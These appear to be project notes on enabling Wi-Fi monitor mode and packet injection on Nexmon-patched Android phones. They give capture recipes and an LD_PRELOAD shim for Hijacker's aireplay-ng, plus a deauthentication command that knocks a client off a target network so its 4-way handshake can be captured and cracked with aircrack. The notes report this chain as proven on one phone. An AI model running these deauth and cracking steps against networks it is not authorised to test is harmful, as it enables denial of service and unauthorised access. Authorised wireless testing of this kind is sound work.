# Monitor mode & injection — the deep matrix

## Why standard aircrack tools fail here

`airodump-ng` / `aireplay-ng` / `mdk3` (the Kali ones) all fail on this card with
`SIOCSIWMODE not supported` — they share aircrack's **osdep** layer, which the
Nexmon bcmdhd driver doesn't implement. Two ways around it:
- **Capture/RX:** bypass osdep entirely — raw `AF_PACKET` sockets + `nexutil` for
  radio control + `tshark` for parsing (what `nexhunt` does).
- **Injection/TX:** the **Nexmon shim** (below). An external USB adapter would use
  the normal osdep path and needs none of this.

## Monitor mode recipe (portable across builds)

```
# 1. free the channel lock if associated (esp. 5GHz) — GENTLE, no `ip link down`
setprop ctl.stop p2p_supplicant ; setprop ctl.stop wpa_supplicant
ip link set wlan0 up
# 2. set channel BEFORE monitor — send BOTH forms (one is a no-op per build)
nexutil -s0x1001 -v<chanspec>          # phone 1 (chanspec = 0x1000 + ch for 2.4GHz)
nexutil -s30 -i -v<ch>                 # 2020.2 build (WLC_SET_CHANNEL, plain ch)
# 3. enable monitor, verify readback
nexutil -m2                            # expect `monitor: 2`; retry with a ~2s settle
```

- **Never** `ip link set wlan0 down` in monitor — resets it, and a hard down
  leaves marginal units stuck at "read != 2". The gentle disassociate above
  removes the association (which is what pins the channel) while keeping the iface
  up. `ensure_monitor` retries the whole disassoc+enable up to 4×.
- Monitor **persists across channel writes** on these builds — only re-assert `-m2`
  if `monitor_state()` shows it dropped (0 needless re-toggles across a 5-hop scan).
- `__nex_driver_io: error` on every radio write is **normal noise** — ignore it;
  judge by the `monitor: 2` readback.

## Capture & convert

- `tcpdump -i wlan0 -U -Z root -w cap.pcap` (`-Z root`: no tcpdump user; `-U`:
  unbuffered so a live reader sees frames).
- Frames are **radiotap or plain 802.11** by build — detect by peeking the first
  byte (radiotap starts `00 00`); `editcap -T ieee-802-11-radiotap` can add a
  header when needed.
- **`editcap -F pcap`** to force **classic pcap**. The default is pcapng, which
  tshark reads (so detection looks fine) but **aircrack rejects** ("not a pcap /
  Read 0 packets") — a silent crack failure. Always `-F pcap`.
- `_tshark` must drop non-tab lines — tshark prints "Running as user root" to
  stdout and it pollutes parsed rows.

## Injection via the Nexmon shim (the only thing that radiates)

Raw AF_PACKET TX does **not** radiate on Nexmon (`tx_packets` climbs, 0 on-air —
verified across frame variants, pacing, unicast/broadcast). The working path is
Hijacker's method:

- `LD_PRELOAD=libfakeioctl.so` (+ `libnexmon.so`) under **Android `aireplay-ng`**.
  `libfakeioctl` fakes the `SIOCSIWMODE` ioctl and reads `NEXMON_SA_FAMILY`
  (default `ARPHRD_IEEE80211_RADIOTAP`).
- The **chroot's own Kali aireplay does NOT pair with the shim** (netlink-first;
  the shim targets old WEXT). Use Hijacker's **bionic** aireplay + wireless tools.
- Hijacker (`com.hijacker`) bundles them in `/data/data/com.hijacker/files/{bin,lib}`;
  the shim libs are also in `/system/lib/{libfakeioctl,libnexmon}.so`. Stage them
  into the chroot at `/root/nexinj` (visible to both contexts) — `nexhunt`'s
  `tools/stage-inject.sh` does this from the Android side.
- Run with the bionic loader + environment:
  ```
  LD_PRELOAD=/root/nexinj/libfakeioctl.so \
  LD_LIBRARY_PATH=/root/nexinj:/system/lib \
  ANDROID_ROOT=/system ANDROID_DATA=/data \
  /root/nexinj/aireplay-ng --deauth N -a <bssid> [-c <client>] wlan0
  ```
  Wireless tools (iw/iwconfig/…) must also be staged into the chroot's sbin paths
  (aireplay probes them).

**Verify injection before trusting it:** `aireplay-ng -9 wlan0` → "Injection is
working! 100%". A handshake still needs a **client connected** to the target
(deauth kicks it → it reconnects → 4-way); with 0 clients there is never a
handshake regardless of injection.

## Per-unit outcome (this fleet)

- **Phone 1:** clean injector — full chain proven (scan → auto-disassoc → deauth
  kicks a client → 4-way captured in ~7s → aircrack reads it).
- **Phones 2 & 3:** monitor/RX fine; injection flaps ("Network is down" under
  sustained TX) **even with phone 1's exact kernel+firmware** → hardware/power on
  those units. Use passive capture there, or an external adapter for TX.
